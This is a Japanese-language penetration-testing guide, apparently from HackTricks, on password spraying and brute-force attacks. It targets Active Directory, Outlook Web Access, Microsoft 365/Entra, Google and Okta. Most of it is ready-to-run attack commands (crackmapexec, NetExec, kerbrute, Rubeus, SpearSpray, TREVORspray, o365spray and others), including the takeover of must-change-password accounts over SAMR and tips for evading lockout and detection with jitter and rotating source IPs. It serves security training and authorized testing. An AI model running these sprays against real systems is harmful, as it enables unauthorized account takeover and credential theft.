# <span class="translation-source-anchor" id="password-spraying--brute-force"></span>パスワードスプレー／総当たり攻撃

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="password-spraying"></span>**パスワードスプレー**

複数の**有効なユーザー名**が見つかったら、見つかった各ユーザーに対して、最も**よく使われるパスワード**を試すことができます（環境のパスワードポリシーに注意してください）。\
**デフォルト**では、**パスワードの** **最小** **長**は**7**です。

一般的なユーザー名のリストも役立つ場合があります: [https://github.com/insidetrust/statistically-likely-usernames](https://github.com/insidetrust/statistically-likely-usernames)

複数の誤ったパスワードを試すと、**一部のアカウントがロックアウトされる可能性がある**ことに注意してください（デフォルトでは10回を超えるとロックアウトされます）。

### <span class="translation-source-anchor" id="get-password-policy"></span>パスワードポリシーの取得

ユーザーの認証情報を持っている場合、またはドメインユーザーとしてシェルを利用できる場合は、次の方法で**パスワードポリシーを取得できます**:

```bash
# From Linux
crackmapexec <IP> -u 'user' -p 'password' --pass-pol

enum4linux -u 'username' -p 'password' -P <IP>

rpcclient -U "" -N 10.10.10.10;
rpcclient $>querydominfo

ldapsearch -h 10.10.10.10 -x -b "DC=DOMAIN_NAME,DC=LOCAL" -s sub "*" | grep -m 1 -B 10 pwdHistoryLength

# From Windows
net accounts

(Get-DomainPolicy)."SystemAccess" #From powerview
```

### <span class="translation-source-anchor" id="exploitation-from-linux-or-all"></span>Linuxからの悪用（またはすべて）

- **crackmapexec**を使用:

```bash
crackmapexec smb <IP> -u users.txt -p passwords.txt
# Local Auth Spray (once you found some local admin pass or hash)
## --local-auth flag indicate to only try 1 time per machine
crackmapexec smb --local-auth 10.10.10.10/23 -u administrator -H 10298e182387f9cab376ecd08491764a0 | grep +
```

- SMB/WinRMに対する標的型の低ノイズなスプレーには、**NetExec（CMEの後継）** を使用:

```bash
# Optional: generate a hosts entry to ensure Kerberos FQDN resolution
netexec smb <DC_IP> --generate-hosts-file hosts && cat hosts /etc/hosts | sudo sponge /etc/hosts

# Spray a single candidate password against harvested users over SMB
netexec smb <DC_FQDN> -u users.txt -p 'Password123!' \
  --continue-on-success --no-bruteforce --shares

# Validate a hit over WinRM (or use SMB exec methods)
netexec winrm <DC_FQDN> -u <username> -p 'Password123!' -x "whoami"

# Tip: sync your clock before Kerberos-based auth to avoid skew issues
sudo ntpdate <DC_FQDN>
```

- [**kerbrute**](https://github.com/ropnop/kerbrute)（Go）を使用

```bash
# Password Spraying
./kerbrute_linux_amd64 passwordspray -d lab.ropnop.com [--dc 10.10.10.10] domain_users.txt Password123
# Brute-Force
./kerbrute_linux_amd64 bruteuser -d lab.ropnop.com [--dc 10.10.10.10] passwords.lst thoffman
```

- [**spray**](https://github.com/Greenwolf/Spray) _**（ロックアウトを避けるため、試行回数を指定できます）:**_<sup>[[3]](#references)</sup>

```bash
spray.sh -smb <targetIP> <usernameList> <passwordList> <AttemptsPerLockoutPeriod> <LockoutPeriodInMinutes> <DOMAIN>
```

- [**kerbrute**](https://github.com/TarlogicSecurity/kerbrute)（Python）を使用 - 推奨しません。動作しない場合があります。<sup>[[2]](#references)</sup>

```bash
python kerbrute.py -domain jurassic.park -users users.txt -passwords passwords.txt -outputfile jurassic_passwords.txt
python kerbrute.py -domain jurassic.park -users users.txt -password Password123 -outputfile jurassic_passwords.txt
```

- **Metasploit**の`scanner/smb/smb_login`モジュールを使用:

![パスワードスプレー - 総当たり攻撃: Metasploitのscanner/smb/smb loginモジュールを使用](<../../images/image (745).png>)

- **rpcclient**を使用:<sup>[[6]](#references)</sup>

```bash
# https://www.blackhillsinfosec.com/password-spraying-other-fun-with-rpcclient/
for u in $(cat users.txt); do
    rpcclient -U "$u%Welcome1" -c "getusername;quit" 10.10.10.10 | grep Authority;
done
```

#### <span class="translation-source-anchor" id="from-windows"></span>Windowsから

- ブルートフォースモジュールを備えたバージョンの[Rubeus](https://github.com/Zer1t0/Rubeus)を使用:

```bash
# with a list of users
.\Rubeus.exe brute /users:<users_file> /passwords:<passwords_file> /domain:<domain_name> /outfile:<output_file>

# check passwords for all users in current domain
.\Rubeus.exe brute /passwords:<passwords_file> /outfile:<output_file>
```

- [**Invoke-DomainPasswordSpray**](https://github.com/dafthack/DomainPasswordSpray/blob/master/DomainPasswordSpray.ps1)を使用（デフォルトでドメインからユーザーを生成し、ドメインからパスワードポリシーを取得して、それに応じて試行回数を制限できます）:<sup>[[4]](#references)</sup>

```bash
Invoke-DomainPasswordSpray -UserList .\users.txt -Password 123456 -Verbose
```

- [**Invoke-SprayEmptyPassword.ps1**](https://github.com/S3cur3Th1sSh1t/Creds/blob/master/PowershellScripts/Invoke-SprayEmptyPassword.ps1)を使用

```
Invoke-SprayEmptyPassword
```

### <span class="translation-source-anchor" id="identify-and-take-over-password-must-change-at-next-logon-accounts-samr"></span>「次回ログオン時にパスワード変更が必要」なアカウントの特定と乗っ取り（SAMR）

ノイズの少ない手法として、無害なパスワードまたは空のパスワードをスプレーし、STATUS_PASSWORD_MUST_CHANGEを返すアカウントを検出します。これは、パスワードが強制的に期限切れになっており、古いパスワードを知らなくても変更できることを示します。<sup>[[9]](#references)[[10]](#references)</sup>

Workflow:
- ユーザーを列挙（SAMR経由のRID総当たり）して、標的リストを作成:

{{#ref}}
../../network-services-pentesting/pentesting-smb/rpcclient-enumeration.md
{{#endref}}

```bash
# NetExec (null/guest) + RID brute to harvest users
netexec smb <dc_fqdn> -u '' -p '' --rid-brute | awk -F'\\\\| ' '/SidTypeUser/ {print $3}' > users.txt
```

- 空のパスワードを試し、成功した場合は処理を続けて、次回ログオン時に変更が必要なアカウントを取得します:

```bash
# Will show valid, lockout, and STATUS_PASSWORD_MUST_CHANGE among results
netexec smb <DC.FQDN> -u users.txt -p '' --continue-on-success
```

- 成功したアカウントごとに、NetExecのモジュールを使ってSAMR経由でパスワードを変更します（「変更必須」が設定されている場合、古いパスワードは不要です）:

```bash
# Strong complexity to satisfy policy
env NEWPASS='P@ssw0rd!2025#' ; \
netexec smb <DC.FQDN> -u <User> -p '' -M change-password -o NEWPASS="$NEWPASS"

# Validate and retrieve domain password policy with the new creds
netexec smb <DC.FQDN> -u <User> -p "$NEWPASS" --pass-pol
```

運用上の注意:
- Kerberosベースの操作を行う前に、ホストの時計がDCと同期していることを確認してください: `sudo ntpdate <dc_fqdn>`。
- 一部のモジュール（例: RDP/WinRM）で[+]があり、(Pwn3d!)がない場合、資格情報は有効ですが、アカウントに対話型ログオンの権限がありません。

## <span class="translation-source-anchor" id="brute-force"></span>総当たり攻撃

```bash
legba kerberos --target 127.0.0.1 --username admin --password wordlists/passwords.txt --kerberos-realm example.org
```

### <span class="translation-source-anchor" id="kerberos-pre-auth-spraying-with-ldap-targeting-and-pso-aware-throttling-spearspray"></span>LDAPを対象指定に用い、PSOを考慮したスロットリングを行うKerberos事前認証スプレー（SpearSpray）

Kerberos事前認証ベースのスプレーは、SMB/NTLM/LDAPバインドの試行に比べてノイズを減らし、ADのアカウントロックアウトポリシーにも適合しやすくなります。SpearSprayは、LDAPによる対象指定、パターンエンジン、ポリシー認識（ドメインポリシー + PSO + badPwdCountのバッファ）を組み合わせ、正確かつ安全にスプレーを実行します。また、侵害したプリンシパルにNeo4jでタグを付け、BloodHoundの経路探索に利用できます。<sup>[[1]](#references)</sup>

主な機能:
- ページングとLDAPSに対応したLDAPユーザー検索。必要に応じてカスタムLDAPフィルターも使用できます。
- ドメインのロックアウトポリシーとPSOを考慮したフィルタリングにより、設定可能な試行回数のバッファ（しきい値）を確保し、ユーザーのロックアウトを回避します。
- 高速なgssapiバインディングを使用したKerberos事前認証の検証（DCでは4625ではなく4768/4771が生成されます）。
- ユーザーごとのパターンベースのパスワード生成。各ユーザーのpwdLastSetから導出した名前や時間的な値などの変数を使用します。
- スレッド、ジッター、最大リクエスト数/秒によるスループット制御。
- BloodHoundで所有済みユーザーをマークするための、オプションのNeo4j連携。

基本的な使い方と検索:

```bash
# List available pattern variables
spearspray -l

# Basic run (LDAP bind over TCP/389)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local

# LDAPS (TCP/636)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local --ssl
```

対象指定とパターン制御:

```bash
# Custom LDAP filter (e.g., target specific OU/attributes)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local \
  -q "(&(objectCategory=person)(objectClass=user)(department=IT))"

# Use separators/suffixes and an org token consumed by patterns via {separator}/{suffix}/{extra}
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -sep @-_ -suf !? -x ACME
```

ステルス性と安全性の制御:

```bash
# Control concurrency, add jitter, and cap request rate
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -t 5 -j 3,5 --max-rps 10

# Leave N attempts in reserve before lockout (default threshold: 2)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -thr 2
```

Neo4j/BloodHoundによる情報拡充:

```bash
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -nu neo4j -np bloodhound --uri bolt://localhost:7687
```

パターンシステムの概要（patterns.txt）:

```text
# Example templates consuming per-user attributes and temporal context
{name}{separator}{year}{suffix}
{month_en}{separator}{short_year}{suffix}
{season_en}{separator}{year}{suffix}
{samaccountname}
{extra}{separator}{year}{suffix}
```

使用可能な変数:
- {name}、{samaccountname}
- 各ユーザーの pwdLastSet（または whenCreated）に基づく時間情報：{year}、{short_year}、{month_number}、{month_en}、{season_en}
- 組み立て用ヘルパーと組織トークン：{separator}、{suffix}、{extra}

運用上の注意:
- 最も信頼性の高い badPwdCount とポリシー関連情報を取得するには、-dc を指定して PDC エミュレーターへのクエリを優先してください。
- badPwdCount は観測期間の後、次の試行時にリセットされます。安全を保つため、しきい値とタイミングを考慮してください。
- Kerberos の事前認証の試行は、DC のテレメトリに 4768/4771 として記録されます。検知を避けるため、ジッターとレート制限を使ってください。

> ヒント：SpearSpray のデフォルトの LDAP ページサイズは 200 です。必要に応じて -lps で調整してください。

## <span class="translation-source-anchor" id="outlook-web-access"></span>Outlook の Web アクセス

Outlook の**パスワードスプレー**には、複数のツールがあります。

- [MSF Owa_login](https://www.rapid7.com/db/modules/auxiliary/scanner/http/owa_login/)を使用
- [MSF Owa_ews_login](https://www.rapid7.com/db/modules/auxiliary/scanner/http/owa_ews_login/)を使用
- [Ruler](https://github.com/sensepost/ruler)を使用（信頼性が高い!)<sup>[[5]](#references)</sup>
- [DomainPasswordSpray](https://github.com/dafthack/DomainPasswordSpray)を使用（PowerShell）
- [MailSniper](https://github.com/dafthack/MailSniper)を使用（PowerShell）

これらのツールを使うには、ユーザーリストと、スプレーに使うパスワード（または少数のパスワードリスト）が必要です。

```bash
./ruler-linux64 --domain reel2.htb -k brute --users users.txt --passwords passwords.txt --delay 0 --verbose
    [x] Failed: larsson:Summer2020
    [x] Failed: cube0x0:Summer2020
    [x] Failed: a.admin:Summer2020
    [x] Failed: c.cube:Summer2020
    [+] Success: s.svensson:Summer2020
```

## <span class="translation-source-anchor" id="microsoft-365--entra-id"></span>Microsoft 365 / Microsoft Entra ID

クラウドへのスプレーを行う前に、テナントが**マネージド**、**フェデレーション**、**ハイブリッド**のどれに該当するかを確認してください。エンドポイントやロックアウトの挙動は、オンプレミス AD とは異なる場合があります。Microsoft Entra の**スマート ロックアウト**では、繰り返しのパスワード推測がロックアウトの上限にどう影響するかが変わります。<sup>[[7]](#references)</sup>

- **同じ誤ったパスワード**を繰り返してもロックアウトカウンターは増え続けませんが、**新しい候補**を試すと増加します。
- **使い慣れた**場所と**使い慣れていない**場所では、**別々の**カウンターが使われます。
- **パススルー認証（PTA）** を使用するテナントでは、誤ったパスワードのハッシュ追跡による保護が得られないため、従来のロックアウトの影響を受けやすい対象と同様に扱ってください。

実際には、**1 ラウンドにつき 1 つのパスワード**を試し、ラウンド間に十分な間隔を空け、推測を送信する前にテナントの実際の認証フローを特定できるツールを優先してください。

- [**TREVORspray**](https://github.com/blacklanternsecurity/TREVORspray)では、テナントを偵察して`token_endpoint`を特定し、`msol`/`adfs`/`owa`/`okta`に対してスプレーを実行し、複数の送信元 IP を経由してトラフィックを切り替えられます。

```bash
# Enumerate tenant info, autodiscover, and the token endpoint
trevorspray --recon corp.com

# Spray against the discovered token endpoint with delay/jitter
trevorspray -u users.txt -p 'Winter2025!' \
  --url https://login.windows.net/<tenant-id>/oauth2/token \
  --delay 5 --jitter 3 --lockout-delay 60

# Round-robin between multiple SSH egress points
trevorspray -u users.txt -p 'Winter2025!' \
  --url https://login.windows.net/<tenant-id>/oauth2/token \
  --ssh root@1.2.3.4 root@4.3.2.1 --delay 5
```

- [**Spray365**](https://github.com/MarkoH17/Spray365)では、中断後に再開可能な**実行プラン**を事前に作成し、認証順序をランダム化して、ロックアウト期間に入らないよう**ユーザーごとの最小待機時間**を設定できます。

```bash
# Generate a plan with shuffled auth order and a per-user minimum delay
python3 spray365.py generate normal -ep plan.s365 -d corp.com \
  -u users.txt -pf passwords.txt --delay 30 -mD 1800 \
  -S -rUA

# Execute the plan and abort after observing several lockouts
python3 spray365.py spray -ep plan.s365 -l 5
```

- [**o365spray**](https://github.com/0xZDH/o365spray)を使うと、テナントを検証し、`onedrive`などのモジュールでユーザーを列挙し、ロックアウト期間ごとに**ユーザーあたり1回だけ試行**する形で`oauth2`または`adfs`経由のスプレーを実行できます。すでにFireProx APIをお持ちの場合は、`--proxy-url`で指定して送信元IPを分散させます。

```bash
o365spray --validate --domain corp.com
o365spray --enum -U users.txt --domain corp.com --enum-module onedrive
o365spray --spray -U valid.txt -P passwords.txt --count 1 --lockout 15 --domain corp.com
```

最近のオペレーターの手法は、**分散型クラウドスプレー**にも移行しています。[**TeamFiltration**](https://github.com/Flangvik/TeamFiltration)は、時間枠、パスワードのシャッフル、ADFS/M365へのスプレー、自動的な認証後のデータ持ち出しに対応しています。最近の実際の悪用事例では、**Microsoft Teams API**によるアカウント列挙と**AWSリージョンのローテーション**も利用され、複数の送信元地域にまたがってスプレー攻撃の波が分散されました。<sup>[[8]](#references)</sup>

## Google

- [https://github.com/ustayready/CredKing/blob/master/credking.py](https://github.com/ustayready/CredKing/blob/master/credking.py)

## Okta

- [https://github.com/ustayready/CredKing/blob/master/credking.py](https://github.com/ustayready/CredKing/blob/master/credking.py)
- [https://github.com/Rhynorater/Okta-Password-Sprayer](https://github.com/Rhynorater/Okta-Password-Sprayer)
- [https://github.com/knavesec/CredMaster](https://github.com/knavesec/CredMaster)

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [SpearSpray – ユーザーインテリジェンスでActive Directoryのパスワードスプレーを強化](https://github.com/sikumy/spearspray)
- [2] [TarlogicSecurity/kerbrute – Impacket（Python）を使ったKerberosブルートフォース攻撃](https://github.com/TarlogicSecurity/kerbrute)
- [3] [Spray – Active Directory認証情報向けパスワードスプレーツール](https://github.com/Greenwolf/Spray)
- [4] [Active Directoryのパスワードスプレー](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/active-directory-password-spraying)
- [5] [Outlook Web Accessへのパスワードスプレー：リモートシェル](https://www.ired.team/offensive-security/initial-access/password-spraying-outlook-web-access-remote-shell)
- [6] [RPCCLIENTでのパスワードスプレーとその他のあれこれ](https://www.blackhillsinfosec.com/?p=5296)
- [7] [Microsoft Entraのスマートロックアウト](https://learn.microsoft.com/en-us/entra/identity/authentication/howto-password-smart-lockout)
- [8] [Proofpoint：攻撃者がTeamFiltrationを解き放つ：アカウント乗っ取りキャンペーン](https://www.proofpoint.com/us/blog/threat-insight/attackers-unleash-teamfiltration-account-takeover-campaign)
- [9] [HTB Sendai – 0xdf：スプレーからgMSAを経てDA/SYSTEMへ](https://0xdf.gitlab.io/2025/08/28/htb-sendai.html)
- [10] [HTB: Baby — 匿名LDAP → パスワードスプレー → SeBackupPrivilege → ドメイン管理者](https://0xdf.gitlab.io/2025/09/19/htb-baby.html)

{{#include ../../banners/hacktricks-training.md}}
